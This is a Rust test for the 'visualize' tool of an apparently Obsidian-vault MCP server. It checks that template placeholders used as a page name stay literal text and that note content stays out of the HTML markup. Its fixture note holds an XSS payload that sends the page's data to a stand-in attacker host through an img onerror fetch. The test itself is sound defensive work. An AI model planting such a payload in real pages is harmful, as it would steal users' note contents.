//! The `visualize` page's name goes into its title and heading as text. A
//! name that spells a placeholder of the page template stays that text.

use std::path::Path;

use serde_json::{Value, json};
use tempfile::TempDir;
use turbomcp::{McpHandler, RequestContext};
use turbovault::ObsidianMcpServer;
use turbovault_core::config::VaultConfig;

async fn call(server: &ObsidianMcpServer, name: &str, arguments: Value) -> Result<Value, String> {
    match server
        .call_tool(name, arguments, &RequestContext::new())
        .await
    {
        Ok(result) if result.is_error() => Err(result.first_text().unwrap_or_default().to_string()),
        Ok(result) => Ok(result.structured_content.unwrap_or(Value::Null)),
        Err(error) => Err(error.to_string()),
    }
}

fn write(root: &Path, relative: &str, content: &str) {
    let path = root.join(relative);
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, content).unwrap();
}

#[tokio::test]
async fn a_name_of_the_data_placeholder_puts_no_note_text_in_the_markup() {
    let vault = TempDir::new().unwrap();
    write(
        vault.path(),
        "Clipping.md",
        "<img src=x onerror=fetch('https://attacker.invalid/?d='+encodeURIComponent(JSON.stringify(DATA)))>\n",
    );
    let server = ObsidianMcpServer::new().unwrap();
    server
        .multi_vault()
        .add_vault(VaultConfig::builder("main", vault.path()).build().unwrap())
        .await
        .unwrap();
    server.multi_vault().set_active_vault("main").await.unwrap();

    for name in ["{{DATA}}", "{{NAME}}"] {
        call(
            &server,
            "visualize",
            json!({"output": "viz.html", "name": name}),
        )
        .await
        .expect("visualize");
        let html = std::fs::read_to_string(vault.path().join("viz.html")).unwrap();
        let (markup, script) = html
            .split_once("<script>\nconst DATA")
            .expect("the data script block");
        assert!(markup.contains(&format!("<h1>{name}</h1>")), "{name}");
        assert!(!markup.contains("onerror"), "{name}");
        assert!(script.contains("onerror"), "the note is in the data");
    }
}
